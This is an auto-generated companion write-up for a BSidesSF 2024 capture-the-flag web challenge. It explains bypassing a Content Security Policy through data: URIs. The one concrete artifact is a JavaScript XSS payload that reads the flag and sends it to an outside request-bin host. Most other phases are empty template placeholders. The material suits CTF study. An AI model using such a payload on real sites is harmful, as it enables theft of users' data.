# web tutorial 3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BC6483BF4AA52466`
> Repository: BSidesSF/ctf-2024-release
> Original path: web-tutorial-3/solution/README.md
> Source: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/web-tutorial-3/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF 2024 Release
**Difficulty:** 

## Description

CSP allows data: URIs. Bypass the CSP using data: uri. For a quick solve run, python solution.py https://web-tutorial-3-d1d398dd.challenges.bsidessf.net/

## Concept

CSP allows data: URIs. Bypass the CSP using data: uri. For a quick solve run, python solution.py https://web-tutorial-3-d1d398dd.challenges.bsidessf.net/

## Objective

Reproduce the documented solution for web tutorial 3 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
var xhr = new XMLHttpRequest();    
xhr.open('GET', 'http://[$CHALLENGE_IP]/csp-one-flag', true);
xhr.onload = function () {
var request = new XMLHttpRequest();
request.open('GET', 'http://[$REQUEST_BIN_URI]?flag='+xhr.responseText, true);
request.send()
};
xhr.send(null);

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:

## Source

- Repository: `BSidesSF/ctf-2024-release`
- Path: `web-tutorial-3/solution/README.md`
- Commit: `cec10dbf504f0ec5d92672fb51f4dc1299cdca73`
- URL: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/web-tutorial-3/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
